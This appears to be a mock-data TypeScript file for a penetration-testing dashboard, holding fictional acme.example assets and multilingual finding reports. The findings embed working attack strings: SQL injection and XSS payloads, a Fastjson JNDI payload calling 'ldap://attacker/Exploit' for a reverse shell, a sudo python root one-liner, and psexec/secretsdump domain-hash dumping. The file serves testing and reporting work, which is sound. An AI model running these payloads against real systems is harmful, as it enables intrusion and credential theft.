    last_seen: T("2026-07-25T21:00:00Z"),
  },
  {
    id: 22,
    type: "ip",
    company_id: 1,
    task_ids: [1],
    ip: "10.10.10.20",
    c_segment: "10.10.10.0",
    open_ports: [{ port: 8080, service: "http-proxy" }],
    last_seen: T("2026-07-25T21:00:00Z"),
  },
  {
    id: 23,
    type: "service",
    company_id: 1,
    task_ids: [1],
    ip: "10.10.10.20",
    port: 8080,
    service_type: "http",
    service_name: "Jenkins 2.289",
    last_seen: T("2026-07-25T21:35:00Z"),
  },
  {
    id: 24,
    type: "service",
    company_id: 1,
    task_ids: [1],
    ip: "10.10.10.10",
    port: 445,
    service_type: "smb",
    service_name: "Windows Server 2019 DC",
    last_seen: T("2026-07-25T23:55:00Z"),
  },
  {
    id: 25,
    type: "app",
    company_id: 1,
    task_ids: [1],
    url: "http://10.10.10.20:8080",
    app_name: L("Jenkins (内部)","Jenkins (internal)","Jenkins (внутренний)","Jenkins（内部）","Jenkins(내부)"),
    category: "ci",
    status_code: 200,
    content_length: 14200,
    page_title: "Jenkins Dashboard",
    technologies: ["Jenkins", "Java"],
    last_seen: T("2026-07-25T21:35:00Z"),
  },
  {
    id: 26,
    type: "endpoint",
    company_id: 1,
    task_ids: [1],
    url: "http://10.10.10.20:8080/script",
    method: "GET",
    status_code: 200,
    last_seen: T("2026-07-25T21:35:00Z"),
  },
];

export const assetCounts: Record<string, number> = assets.reduce<Record<string, number>>((m, a) => {
  m[a.type] = (m[a.type] ?? 0) + 1;
  return m;
}, {});

// assetRef는 자산 id를 finding에 붙는 자산 참조로 바꾼다(label은 백엔드 coverageNodeLabel의
// 값 선택 순서와 같음: URL > 도메인 > IP > 앱 이름). 「자산별」 뷰의 트리는 이 참조로
// 발견 항목을 자산에 연결한다.
function assetRef(id: number): FindingAsset {
  const asset = assets.find((candidate) => candidate.id === id);
  if (!asset) throw new Error(`mock assetRef: unknown asset ${id}`);
  return {
    id: String(id),
    type: asset.type,
    label: asset.url || asset.domain || asset.ip || asset.app_name || String(id),
  };
}

// ── Findings ─────────────────────────────────────────────────────────────────
export const findings: Finding[] = [
  {
    id: "f-1",
    assets: [assetRef(18)],
    vulnclass: "SQL Injection",
    name: L("官网搜索接口报错型 SQL 注入","Error-based SQL injection in site search API","SQL-инъекция (error-based) в поисковом API сайта","サイト検索APIのエラーベースSQLインジェクション","사이트 검색 API 오류 기반 SQL 인젝션"),
    severity: "high",
    status: "pending",
    report:
      '## 취약점 개요\n\n`www.acme.example/search`의 `q` 매개변수에 **오류 기반 SQL 인젝션**(MSSQL)이 존재하여 데이터베이스 버전, 스키마 구조, 나아가 민감 데이터까지 읽을 수 있습니다.\n\n## 영향\n\n- `acme_prod` 데이터베이스의 테이블 구조와 사용자/주문 데이터를 읽을 수 있음\n- 오류 반향 덕분에 익스플로잇을 빠르게 구성할 수 있어 위험이 높음\n\n## 재현 단계\n\n1. 오류 기반 인젝션 유발:\n\n```\nGET /search?q=1\' AND 1=CONVERT(int,@@version)--\n```\n\n2. 응답에 MSSQL 버전 오류가 반향되어 인젝션 가능함을 확인\n3. 데이터베이스 추가 열거: `sqlmap -u "https://www.acme.example/search?q=1" --dbs`\n\n## 수정 권고\n\n- 모두 매개변수화 쿼리/프리페어드 스테이트먼트로 바꾸고 문자열 연결을 근절\n- 운영 환경의 상세 오류 반향 비활성화\n- 데이터베이스 계정에 최소 권한을 적용하고 `xp_cmdshell` 등 위험한 확장을 비활성화\n',
    summary: L("www.acme.example/search q 参数存在报错型 SQL 注入","www.acme.example/search q parameter is error-based SQL injectable","Параметр q на www.acme.example/search уязвим к error-based SQLi","www.acme.example/search の q パラメータにエラーベースSQLインジェクション","www.acme.example/search q 파라미터에 오류 기반 SQL 인젝션"),
    evidence: L("GET /search?q=1' AND 1=CONVERT(int,@@version)-- → 返回 MSSQL 版本报错，可读库结构。","GET /search?q=1' AND 1=CONVERT(int,@@version)-- → returns the MSSQL version error; schema readable.","GET /search?q=1' AND 1=CONVERT(int,@@version)-- → возвращает ошибку версии MSSQL; схема читается.","GET /search?q=1' AND 1=CONVERT(int,@@version)-- → MSSQL バージョンのエラーを返し、スキーマが読み取れる。","GET /search?q=1' AND 1=CONVERT(int,@@version)-- → MSSQL 버전 오류 반환, 스키마 읽기 가능."),
    intent_id: "i-2",
    task_id: "t-acme-web",
    task_description: L("Acme 官网与后台外部渗透","Acme web & admin external pentest","Внешний пентест сайта и админки Acme","Acme ウェブ・管理画面外部ペネトレ","Acme 웹·관리자 외부 침투"),
    ts: T("2026-07-26T01:20:00Z"),
  },
  {
    id: "f-2",
    assets: [assetRef(15)],
    vulnclass: "IDOR",
    severity: "high",
    status: "pending",
    summary: L("api.acme.example/v1/orders?id= 可越权读取他人订单","api.acme.example/v1/orders?id= allows reading other users' orders (IDOR)","api.acme.example/v1/orders?id= позволяет читать чужие заказы (IDOR)","api.acme.example/v1/orders?id= で他ユーザーの注文を閲覧可能（IDOR）","api.acme.example/v1/orders?id=로 타인 주문 열람 가능(IDOR)"),
    evidence: L("将 id=1001 改为 id=1002 返回他人订单（含收货地址、手机号），无归属校验。","Changing id=1001 to id=1002 returns another user's order (address, phone) — no ownership check.","Замена id=1001 на id=1002 возвращает чужой заказ (адрес, телефон) — без проверки владельца.","id=1001 を id=1002 に変えると他人の注文（住所・電話番号）が返る。所有者検証なし。","id=1001을 id=1002로 바꾸면 타인 주문 반환(주소·전화번호). 소유자 검증 없음."),
    intent_id: "i-5",
    task_id: "t-acme-api",
    task_description: L("api.acme.example 越权与注入测试","api.acme.example IDOR & injection testing","Тесты IDOR и инъекций api.acme.example","api.acme.example 越権（IDOR）とインジェクション検査","api.acme.example IDOR·인젝션 테스트"),
    ts: T("2026-07-26T02:44:00Z"),
  },
  {
    id: "f-3",
    assets: [assetRef(3)],
    vulnclass: "Weak JWT",
    severity: "high",
    status: "pending",
    summary: L("API JWT 使用弱密钥、可离线爆破伪造","API JWT uses a weak secret - offline brute-force and forgery possible","API JWT использует слабый секрет - возможен офлайн-подбор и подделка","API JWTの秘密鍵が弱く、オフライン解析で偽造可能","API JWT가 약한 시크릿 사용 - 오프라인 위조 가능"),
    evidence: L("HS256，密钥 'secret'，john 5 秒破解 → 可伪造任意 sub 越权。","HS256 with secret 'secret' — john cracks it in 5 seconds; any sub can be forged for authorization bypass.","HS256 с ключом 'secret' — john взламывает за 5 секунд; можно подделать любой sub.","HS256、鍵 'secret'。john で 5 秒解読 → 任意の sub を偽造し越権可能。","HS256, 키 'secret', john 5초 크랙 → 임의 sub 위조로 권한 우회 가능."),
    task_id: "t-acme-api",
    task_description: L("api.acme.example 越权与注入测试","api.acme.example IDOR & injection testing","Тесты IDOR и инъекций api.acme.example","api.acme.example 越権（IDOR）とインジェクション検査","api.acme.example IDOR·인젝션 테스트"),
    ts: T("2026-07-26T03:02:00Z"),
  },
  {
    id: "f-4",
    assets: [assetRef(18)],
    vulnclass: "Reflected XSS",
    severity: "medium",
    status: "pending",
    summary: L("搜索页对 q 参数未转义，反射型 XSS","Search page reflects q unescaped - reflected XSS","Поисковая страница не экранирует q - reflected XSS","検索ページが q を未エスケープで反映（反射型XSS）","검색 페이지가 q를 미이스케이프 반영 - 반사형 XSS"),
    evidence: L("q=<script>alert(document.domain)</script> 原样回显于结果标题。","q=<script>alert(document.domain)</script> is reflected verbatim in the result title.","q=<script>alert(document.domain)</script> отражается как есть в заголовке результатов.","q=<script>alert(document.domain)</script> が結果タイトルにそのまま反映。","q=<script>alert(document.domain)</script>가 결과 제목에 그대로 반영."),
    task_id: "t-acme-web",
    task_description: L("Acme 官网与后台外部渗透","Acme web & admin external pentest","Внешний пентест сайта и админки Acme","Acme ウェブ・管理画面外部ペネトレ","Acme 웹·관리자 외부 침투"),
    ts: T("2026-07-25T22:10:00Z"),
  },
  {
    id: "f-5",
    assets: [assetRef(2)],
    vulnclass: "Exposed .git",
    severity: "medium",
    status: "pending",
    summary: L("www.acme.example 暴露 .git 目录，可还原源码","www.acme.example exposes a .git directory - source recoverable","www.acme.example отдаёт каталог .git - исходники восстанавливаются","www.acme.example が .git を公開（ソース復元可能）","www.acme.example이 .git 노출 - 소스 복원 가능"),
    evidence: L("GET /.git/HEAD → 200；git-dumper 还原出后端源码与数据库连接串注释。","GET /.git/HEAD → 200; git-dumper recovers backend source and a database connection-string comment.","GET /.git/HEAD → 200; git-dumper восстанавливает исходники и комментарий со строкой подключения к БД.","GET /.git/HEAD → 200。git-dumper でバックエンドソースと DB 接続文字列のコメントを復元。","GET /.git/HEAD → 200; git-dumper로 백엔드 소스·DB 연결 문자열 주석 복원."),
    task_id: "t-acme-web",
    task_description: L("Acme 官网与后台外部渗透","Acme web & admin external pentest","Внешний пентест сайта и админки Acme","Acme ウェブ・管理画面外部ペネトレ","Acme 웹·관리자 외부 침투"),
    ts: T("2026-07-25T20:30:00Z"),
  },
  {
    id: "f-6",
    assets: [assetRef(17)],
    vulnclass: "Default Credentials",
    severity: "high",
    status: "pending",
    summary: L("admin.acme.example 后台默认口令 admin/admin123","admin.acme.example admin panel uses default credentials admin/admin123","Админка admin.acme.example использует дефолтные admin/admin123","admin.acme.example 管理画面が既定パス admin/admin123 のまま","admin.acme.example 관리자 기본 계정 admin/admin123"),
    evidence: L("登录成功，进入管理后台，可管理用户与订单。","Sign-in succeeds — the admin panel opens with user and order management.","Вход успешен — открывается админка с управлением пользователями и заказами.","ログイン成功。管理画面に入り、ユーザーと注文を管理できる。","로그인 성공, 관리자 진입. 사용자·주문 관리 가능."),
    intent_id: "i-3",
    task_id: "t-acme-web",
    task_description: L("Acme 官网与后台外部渗透","Acme web & admin external pentest","Внешний пентест сайта и админки Acme","Acme ウェブ・管理画面外部ペネトレ","Acme 웹·관리자 외부 침투"),
    ts: T("2026-07-26T03:50:00Z"),
  },
  {
    id: "f-7",
    assets: [assetRef(17)],
    vulnclass: "Open Redirect",
    severity: "low",
    status: "pending",
    summary: L("登录后 next 参数任意跳转","Unvalidated next redirect parameter after login","Невалидированный параметр редиректа next после логина","ログイン後の next パラメータで任意リダイレクト","로그인 후 next 파라미터 임의 리다이렉트"),
    evidence: L("/login?next=https://evil.example 登录后 302 跳到外站。","/login?next=https://evil.example redirects 302 to the external site after login.","/login?next=https://evil.example после входа даёт 302 на внешний сайт.","/login?next=https://evil.example でログイン後 302 で外部サイトへ。","/login?next=https://evil.example 로그인 후 302 외부 사이트 이동."),
    task_id: "t-acme-web",
    task_description: L("Acme 官网与后台外部渗透","Acme web & admin external pentest","Внешний пентест сайта и админки Acme","Acme ウェブ・管理画面外部ペネトレ","Acme 웹·관리자 외부 침투"),
    ts: T("2026-07-25T19:12:00Z"),
  },
  {
    id: "f-8",
    assets: [assetRef(17)],
    vulnclass: "Missing Rate Limit",
    severity: "medium",
    status: "pending",
    summary: L("登录接口无速率限制，可暴力破解","Login endpoint lacks rate limiting - brute-force possible","Логин без ограничения частоты - возможен брутфорс","ログインAPIにレート制限がなく総当たり可能","로그인 API 속도 제한 없음 - 무차별 대입 가능"),
    evidence: L("1000 次/分钟无锁定，无验证码。","1000 attempts/minute with no lockout and no captcha.","1000 попыток/минуту без блокировки и капчи.","毎分 1000 回でロックも CAPTCHA もなし。","분당 1000회, 잠금·캡차 없음."),
    task_id: "t-acme-web",
    task_description: L("Acme 官网与后台外部渗透","Acme web & admin external pentest","Внешний пентест сайта и админки Acme","Acme ウェブ・管理画面外部ペネトレ","Acme 웹·관리자 외부 침투"),
    ts: T("2026-07-25T18:40:00Z"),
  },
  {
    id: "f-9",
    assets: [assetRef(16)],
    vulnclass: "Verbose Error",
    severity: "low",
    status: "pending",
    summary: L("API 500 返回堆栈，泄露路径与框架版本","API 500 responses leak stack traces (paths & framework versions)","Ошибки 500 отдают стек - утечка путей и версий фреймворков","API 500 がスタックトレースを露出（パス・フレームワーク版）","API 500이 스택 트레이스 노출(경로·프레임워크 버전)"),
    evidence: L("触发 500 返回 Node.js 堆栈，泄露绝对路径与依赖版本。","Triggering a 500 returns a Node.js stack trace leaking absolute paths and dependency versions.","Триггер 500 возвращает стек Node.js — абсолютные пути и версии зависимостей.","500 を誘発すると Node.js のスタックが返り、絶対パスと依存バージョンが漏洩。","500 유발 시 Node.js 스택 반환, 절대 경로·의존성 버전 노출."),
    task_id: "t-acme-api",
    task_description: L("api.acme.example 越权与注入测试","api.acme.example IDOR & injection testing","Тесты IDOR и инъекций api.acme.example","api.acme.example 越権（IDOR）とインジェクション検査","api.acme.example IDOR·인젝션 테스트"),
    ts: T("2026-07-25T23:05:00Z"),
  },
  {
    id: "f-10",
    assets: [assetRef(4)],
    vulnclass: "Outdated Component",
    severity: "medium",
    status: "pending",
    summary: L("shop 使用存在已知 RCE 的老版本组件","shop runs components with known RCE vulnerabilities","Магазин использует компоненты с известными RCE","shop が既知RCEのある旧コンポーネントを使用","shop이 알려진 RCE 취약 구버전 컴포넌트 사용"),
    evidence: L("指纹识别到组件 v2.3.1，对应 CVE-2024-xxxx 反序列化 RCE。","Fingerprinted component v2.3.1 maps to CVE-2024-xxxx deserialization RCE.","Компонент v2.3.1 по отпечатку — CVE-2024-xxxx deserialization RCE.","コンポーネント v2.3.1 を指紋識別。CVE-2024-xxxx のデシリアライズRCE に該当。","구성요소 v2.3.1 지문 확인, CVE-2024-xxxx 역직렬화 RCE 해당."),
    task_id: "t-shop-pay",
    task_description: L("shop.acme.example 支付与订单链路","shop.acme.example payment & order flow","Платёжный и заказной контур shop.acme.example","shop.acme.example 決済・注文フロー","shop.acme.example 결제·주문 플로우"),
    ts: T("2026-07-23T15:00:00Z"),
  },
  // ── 외부망→내부망 심층 체인의 고위험 발견 항목(active task)──
  {
    id: "f-11",
    vulnclass: "Hardcoded Credentials",
    severity: "high",
    status: "pending",
    summary: L("泄露源码中硬编码数据库凭据 sa/Acme@2021","Hard-coded DB credentials sa/Acme@2021 exposed in source","В исходниках захардкожены учётные данные БД sa/Acme@2021","ソース内にDB認証 sa/Acme@2021 がハードコード","소스에 DB 자격증명 sa/Acme@2021 하드코딩"),
    evidence: "git-dumper로 www.acme.example/.git을 복원해 config.php를 얻음. 평문 DB 비밀번호가 들어 있으며, 이후 내부망에서 재사용할 수 있음이 확인됨.",
    intent_id: "i6",
    task_id: "t-acme-web",
    task_description: L("Acme 官网与后台外部渗透","Acme web & admin external pentest","Внешний пентест сайта и админки Acme","Acme ウェブ・管理画面外部ペネトレ","Acme 웹·관리자 외부 침투"),
    ts: T("2026-07-25T20:36:00Z"),
  },
  {
    id: "f-12",
    assets: [assetRef(4)],
    vulnclass: "Deserialization RCE",
    name: L("shop 商城 Fastjson 反序列化远程命令执行","Shop Fastjson deserialization RCE","RCE через десериализацию Fastjson в магазине","ショップ Fastjson デシリアライズRCE","쇼핑몰 Fastjson 역직렬화 RCE"),
    severity: "critical",
    status: "confirmed",
    report:
      '## 취약점 개요\n\n`shop.acme.example`의 `/api/import` 인터페이스는 **Fastjson 1.2.24**로 사용자가 제어할 수 있는 JSON을 파싱하며 `safeMode`를 켜지 않아, `@type`으로 임의 클래스를 지정해 **JNDI 인젝션 → 원격 명령 실행**을 유발할 수 있습니다.\n\n## 영향\n\n- 공격자는 인증 없이 DMZ Web 서버에서 임의 명령을 실행할 수 있음(`www-data@dmz-web01`)\n- 이후 권한 상승과 결합하면 내부망으로 들어가는 발판이 됨\n\n## 재현 단계\n\n1. JNDI payload 구성:\n\n```json\n{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker/Exploit","autoCommit":true}\n```\n\n2. `POST /api/import`, `Content-Type: application/json`\n3. 대상이 dnslog로 콜백하고 리버스 셸이 연결됨\n\n## 수정 권고\n\n- Fastjson을 **1.2.83+**로 업그레이드하고 `safeMode` 활성화\n- `/api/import`에 인증과 출처 검증 추가\n- 아웃바운드 제한: 업무 서버가 LDAP/RMI로 직접 외부에 연결하지 못하게 차단\n',
    summary: L("shop.acme.example Fastjson 1.2.24 反序列化远程命令执行","shop.acme.example Fastjson 1.2.24 deserialization RCE","shop.acme.example Fastjson 1.2.24 - RCE через десериализацию","shop.acme.example Fastjson 1.2.24 デシリアライズRCE","shop.acme.example Fastjson 1.2.24 역직렬화 RCE"),
    evidence:
      L("POST /api/import 提交 JNDI payload（@type:JdbcRowSetImpl）→ 回连 dnslog 并落地反弹 shell（www-data@dmz-web01）。","POST /api/import with a JNDI payload (@type:JdbcRowSetImpl) → dnslog callback and a reverse shell lands (www-data@dmz-web01).","POST /api/import с JNDI payload (@type:JdbcRowSetImpl) → колбэк на dnslog и reverse shell (www-data@dmz-web01).","POST /api/import に JNDI payload（@type:JdbcRowSetImpl）→ dnslog コールバックとリバースシェル着地（www-data@dmz-web01）。","POST /api/import로 JNDI payload(@type:JdbcRowSetImpl) → dnslog 콜백 및 리버스 셸 착지(www-data@dmz-web01)."),
    intent_id: "i8",
    task_id: "t-acme-web",
    task_description: L("Acme 官网与后台外部渗透","Acme web & admin external pentest","Внешний пентест сайта и админки Acme","Acme ウェブ・管理画面外部ペネトレ","Acme 웹·관리자 외부 침투"),
    ts: T("2026-07-25T15:40:00Z"),
  },
  {
    id: "f-13",
    assets: [assetRef(19)],
    vulnclass: "Privilege Escalation",
    severity: "high",
    status: "pending",
    summary: L("DMZ 立足点 sudo NOPASSWD 错配可本地提权 root","DMZ foothold sudo NOPASSWD misconfig allows local root escalation","Неверный sudo NOPASSWD на DMZ даёт локальный root","DMZ足がかりの sudo NOPASSWD 誤設定で root 昇格可","DMZ 거점 sudo NOPASSWD 오설정으로 로컬 root 승격"),
    evidence:
      L("sudo -l 显示 (ALL) NOPASSWD: /usr/bin/python3 → sudo python3 -c 'os.setuid(0);os.system(\"/bin/sh\")' 直接拿 root。","sudo -l shows (ALL) NOPASSWD: /usr/bin/python3 — sudo python3 -c 'os.setuid(0);os.system(\"/bin/sh\")' lands root directly.","sudo -l показывает (ALL) NOPASSWD: /usr/bin/python3 — sudo python3 -c 'os.setuid(0);os.system(\"/bin/sh\")' сразу даёт root.","sudo -l が (ALL) NOPASSWD: /usr/bin/python3 を表示 → sudo python3 -c 'os.setuid(0);os.system(\"/bin/sh\")' で直接 root 取得。","sudo -l이 (ALL) NOPASSWD: /usr/bin/python3 표시 → sudo python3 -c 'os.setuid(0);os.system(\"/bin/sh\")'로 바로 root 획득."),
    intent_id: "i9",
    task_id: "t-acme-web",
    task_description: L("Acme 官网与后台外部渗透","Acme web & admin external pentest","Внешний пентест сайта и админки Acme","Acme ウェブ・管理画面外部ペネトレ","Acme 웹·관리자 외부 침투"),
    ts: T("2026-07-25T16:20:00Z"),
  },
  {
    id: "f-14",
    assets: [assetRef(19), assetRef(21)],
    vulnclass: "Network Segmentation",
    severity: "medium",
    status: "pending",
    summary: L("DMZ 主机双网卡直连内网，边界隔离失效","DMZ host has dual NICs into the internal network - segmentation failed","DMZ-хост с двумя NIC во внутреннюю сеть - изоляция нарушена","DMZホストのデュアルNICが内部網に直結（分離無効）","DMZ 호스트 듀얼 NIC가 내부망 직결 - 분리 실패"),
    evidence: L("dmz-web01 第二网卡在 10.10.10.0/24，可从 DMZ 直达域控/文件服务器/Jenkins，越过网络分区。","dmz-web01's second NIC sits in 10.10.10.0/24 — the DC, file server and Jenkins are reachable from the DMZ, bypassing network segmentation.","Вторая NIC dmz-web01 в 10.10.10.0/24 — из DMZ напрямую видны контроллер домена, файловый сервер и Jenkins, вопреки сетевой сегментации.","dmz-web01 の第 2 NIC は 10.10.10.0/24。DMZ からドメコン・ファイルサーバー・Jenkins に直達し、ネットワーク分割を越えています。","dmz-web01의 두 번째 NIC가 10.10.10.0/24에 있어 DMZ에서 도메인 컨트롤러·파일 서버·Jenkins 직접 도달, 네트워크 분할 우회."),
    intent_id: "i10",
    task_id: "t-acme-web",
    task_description: L("Acme 官网与后台外部渗透","Acme web & admin external pentest","Внешний пентест сайта и админки Acme","Acme ウェブ・管理画面外部ペネトレ","Acme 웹·관리자 외부 침투"),
    ts: T("2026-07-25T21:00:00Z"),
  },
  {
    id: "f-15",
    assets: [assetRef(26)],
    vulnclass: "Unauthenticated RCE",
    severity: "high",
    status: "pending",
    summary: L("内部 Jenkins 未授权 Script Console 远程命令执行","Internal Jenkins Script Console unauthenticated RCE","Внутренний Jenkins Script Console - неавторизованный RCE","内部Jenkins Script Consoleが無認証でRCE","내부 Jenkins Script Console 무인증 RCE"),
    evidence:
      L("GET /script 无需登录即可执行 Groovy：'whoami'.execute().text → SYSTEM；并从凭据库导出域账号 acme\\svc_deploy。","GET /script executes Groovy without login: 'whoami'.execute().text → SYSTEM; the domain account acme\\svc_deploy is exported from the credential store.","GET /script исполняет Groovy без входа: 'whoami'.execute().text → SYSTEM; доменная УЗ acme\\svc_deploy выгружена из хранилища.","GET /script はログイン不要で Groovy を実行：'whoami'.execute().text → SYSTEM。凭証ストアからドメイン acme\\svc_deploy も抽出。","GET /script 로그인 없이 Groovy 실행: 'whoami'.execute().text → SYSTEM. 자격증명 저장소에서 도메인 acme\\svc_deploy도 추출."),
    intent_id: "i12",
    task_id: "t-acme-web",
    task_description: L("Acme 官网与后台外部渗透","Acme web & admin external pentest","Внешний пентест сайта и админки Acme","Acme ウェブ・管理画面外部ペネトレ","Acme 웹·관리자 외부 침투"),
    ts: T("2026-07-25T21:50:00Z"),
  },
  {
    id: "f-16",
    assets: [assetRef(21)],
    vulnclass: "Kerberoasting",
    severity: "high",
    status: "pending",
    summary: L("域服务账号 svc_sql 可被 Kerberoast 且口令弱","Domain service account svc_sql is Kerberoastable with a weak password","Сервисная УЗ svc_sql уязвима к Kerberoast, слабый пароль","ドメインサービスアカウント svc_sql が Kerberoast 可能（弱パスワード）","도메인 서비스 계정 svc_sql Kerberoast 가능·약한 암호"),
    evidence: L("GetUserSPNs 请求 svc_sql 的 TGS，hashcat -m 13100 离线破出 Sql@2020，该账号属于 SQL 管理组。","GetUserSPNs requests svc_sql's TGS; hashcat -m 13100 cracks Sql@2020 offline — the account belongs to the SQL admins group.","GetUserSPNs запрашивает TGS svc_sql; hashcat -m 13100 офлайн вскрывает Sql@2020 — учётка в группе SQL-админов.","GetUserSPNs で svc_sql の TGS を要求。hashcat -m 13100 でオフライン解読し Sql@2020 を取得。アカウントは SQL 管理グループ所属。","GetUserSPNs로 svc_sql TGS 요청, hashcat -m 13100 오프라인 크랙으로 Sql@2020 획득. 계정은 SQL 관리 그룹 소속."),
    intent_id: "i13",
    task_id: "t-acme-web",
    task_description: L("Acme 官网与后台外部渗透","Acme web & admin external pentest","Внешний пентест сайта и админки Acme","Acme ウェブ・管理画面外部ペネトレ","Acme 웹·관리자 외부 침투"),
    ts: T("2026-07-25T23:20:00Z"),
  },
  {
    id: "f-17",
    assets: [assetRef(20)],
    vulnclass: "Domain Compromise",
    name: L("内网域控 DC01 完全控制（Domain Admin）","Internal DC01 fully compromised (Domain Admin)","Полный контроль над внутренним DC01 (Domain Admin)","内部DC01完全制御（Domain Admin）","내부 DC01 완전 장악(Domain Admin)"),
    severity: "critical",
    status: "confirmed",
    report:
      "## 취약점 개요\n\n외부망 Fastjson RCE로 DMZ에 거점을 마련하고, sudo 권한 상승, 이중 NIC 관통, Jenkins 미인증 RCE를 거쳐 도메인 계정 `svc_deploy`를 확보했습니다. 이 계정은 **Domain Admins**에 속하며, 최종적으로 도메인 컨트롤러 **DC01**을 완전히 장악했습니다.\n\n## 영향\n\n- 도메인 관리자 권한을 획득하여 도메인 전체의 호스트와 계정을 제어할 수 있음\n- `secretsdump`로 도메인 전체 NTLM 해시(`krbtgt` 포함)를 내보내 골든 티켓을 만들고 장기 잠복할 수 있음\n- 내부 표적 달성\n\n## 재현 단계\n\n1. `svc_deploy`로 로그인해 해시 내보내기:\n\n```\npsexec.py acme/svc_deploy@10.10.10.10\nsecretsdump.py acme/svc_deploy@10.10.10.10\n```\n\n2. DC01의 SYSTEM 권한을 획득하고 도메인 내 모든 해시를 내보냄\n\n## 수정 권고\n\n- 서비스 계정 권한을 축소해 Domain Admins에서 제외하고 계층 관리(tiering) 적용\n- `krbtgt`를 연속 두 번 재설정하고 서비스 계정의 강력한 비밀번호 교체\n- DMZ→내부망 경계 격리와 앞서 언급한 RCE/권한 상승 체인 수정\n",
    summary: L("拿下域控 DC01（Domain Admin）—— 内部靶标达成","Domain controller DC01 compromised (Domain Admin) - objective achieved","Контроллер домена DC01 захвачен (Domain Admin) - цель достигнута","ドメコントローラ DC01 乗っ取り（Domain Admin）- 内部標的達成","도메인 컨트롤러 DC01 장악(Domain Admin) - 내부 표적 달성"),
    evidence:
      L("svc_deploy 属于 Domain Admins，psexec.py 以其登录 DC01 得 SYSTEM，secretsdump 导出全域 NTLM 哈希（含 krbtgt），完成靶标控制。","svc_deploy is in Domain Admins; psexec.py logs into DC01 as SYSTEM and secretsdump dumps all NTLM hashes (incl. krbtgt) — full objective control.","svc_deploy в Domain Admins; psexec.py входит на DC01 как SYSTEM, secretsdump выгружает все NTLM-хеши (вкл. krbtgt) — цель взята под контроль.","svc_deploy は Domain Admins 所属。psexec.py で DC01 に SYSTEM ログインし、secretsdump が全 NTLM ハッシュ（krbtgt 含む）を抽出。標的制御を完了。","svc_deploy는 Domain Admins 소속. psexec.py로 DC01에 SYSTEM 로그인, secretsdump가 전 NTLM 해시(krbtgt 포함) 덤프. 표적 장악 완료."),
    intent_id: "i14",
    task_id: "t-acme-web",
    task_description: L("Acme 官网与后台外部渗透","Acme web & admin external pentest","Внешний пентест сайта и админки Acme","Acme ウェブ・管理画面外部ペネトレ","Acme 웹·관리자 외부 침투"),
    ts: T("2026-07-26T00:20:00Z"),
  },
];

// ── Exploration graph (active task) ──────────────────────────────────────────
// 현행 모델: 루트는 fact/state=origin(「시작점」으로 렌더링)이고, payload는 JSON 문자열이며
// goal은 text, 나머지는 summary를 쓴다. 구조: 루트→목표(spawns)→인텐트(spawns)→사실/취약점(yields),
// 취약점→목표(proves), 힌트→인텐트(derived_from).
const P = (o: Record<string, string>) => JSON.stringify(o);

export const explorationGraph: { nodes: TaskNode[]; edges: Edge[] } = {
  nodes: [
    {
      id: "root",
      type: "fact",
      payload: P({ summary: L("根：acme.example 外网→内网纵深渗透","Root: acme.example external to internal deep-dive","Корень: acme.example внешняя к внутренней сети","ルート：acme.example 外部→内部の縦深侵入","루트: acme.example 외부→내부 종심 침투") }),
      priority: 0,
      state: "origin",
      origin: "system",
      ts: T("2026-07-24T09:12:00Z"),
    },

    // ── 목표(goals agent가 분해하며, 발견에 따라 내부망 표적까지 점차 확대)──
    {
      id: "g1",
      type: "goal",
      payload: P({ text: L("获取 acme.example 后台管理权限","Obtain admin access on acme.example","Получить доступ к админке acme.example","acme.example の管理権限を取得","acme.example 관리자 권한 획득") }),
      priority: 9,
      state: "met",
      origin: "goals",
      ts: T("2026-07-24T09:13:00Z"),
    },
    {
      id: "g2",
      type: "goal",
      payload: P({ text: L("读取用户敏感数据","Read user-sensitive data","Чтение чувствительных данных пользователей","ユーザー機微データの読み取り","사용자 민감 데이터 읽기") }),
      priority: 8,
      state: "open",
      origin: "goals",
      ts: T("2026-07-24T09:13:00Z"),
    },
    {
      id: "g3",
      type: "goal",
      payload: P({ text: L("从外网突破 DMZ，建立内网立足点","Break through the DMZ from outside and establish an internal foothold","Пробить DMZ извне и закрепиться внутри","外部から DMZ を突破し内部の足がかりを築く","외부에서 DMZ 돌파 후 내부 거점 확보") }),
      priority: 9,
      state: "met",
      origin: "goals",
      ts: T("2026-07-25T14:10:00Z"),
    },
    {
      id: "g4",
      type: "goal",
      payload: P({ text: L("内网横向，拿下内部靶标域控 DC01","Move laterally and take the internal target DC01","Латеральное перемещение: захватить DC01","内部横展で DC01 を奪取","내부망 측면 이동으로 DC01 장악") }),
      priority: 10,
      state: "met",
      origin: "goals",
      ts: T("2026-07-25T20:00:00Z"),
    },

    // ── 1계층 · 외부망 정찰 / 외부 취약점 ──
    {
      id: "i1",
      type: "intent",
      payload: P({ summary: L("acme.example 子域枚举与端口扫描","acme.example subdomain enumeration & port scan","Перечисление поддоменов и скан портов acme.example","acme.example サブドメ列挙とポートスキャン","acme.example 서브도메인 열거·포트 스캔") }),
      priority: 6,
      state: "done",
      origin: "planner",
      ts: T("2026-07-24T09:20:00Z"),
    },
    {
      id: "i2",
      type: "intent",
      payload: P({ summary: L("admin 后台默认口令 / 弱口令测试","Admin panel default / weak credential testing","Проверка дефолтных и слабых паролей админки","管理画面の既定・弱パスワード検査","관리자 기본·약한 암호 테스트") }),
      priority: 9,
      state: "done",
      origin: "planner",
      ts: T("2026-07-26T03:30:00Z"),
    },
    {
      id: "i3",
      type: "intent",
      payload: P({ summary: L("枚举后台功能与用户数据接口","Enumerate admin features and user-data endpoints","Перечислить функции админки и эндпоинты данных","管理機能とユーザーデータAPIを列挙","관리 기능·사용자 데이터 API 열거") }),
      priority: 8,
      state: "running",
      origin: "planner",
      ts: T("2026-07-26T03:55:00Z"),
    },
    {
      id: "i4",
      type: "intent",
      payload: P({ summary: L("www.acme.example/search 页 SQL 注入探测","Probe SQL injection on www.acme.example/search","Проверка SQLi на www.acme.example/search","www.acme.example/search の SQLi 探査","www.acme.example/search SQLi 탐지") }),
      priority: 8,
      state: "done",
      origin: "planner",
      ts: T("2026-07-25T22:00:00Z"),
    },
    {
      id: "i5",
      type: "intent",
      payload: P({ summary: L("api.acme.example 订单接口越权(IDOR)测试","IDOR testing on api.acme.example order endpoints","IDOR-тесты эндпоинтов заказов api.acme.example","api.acme.example 注文APIのIDOR検査","api.acme.example 주문 API IDOR 테스트") }),
      priority: 8,
      state: "running",
      origin: "planner",
      ts: T("2026-07-26T02:30:00Z"),
    },
    {
      id: "i6",
      type: "intent",
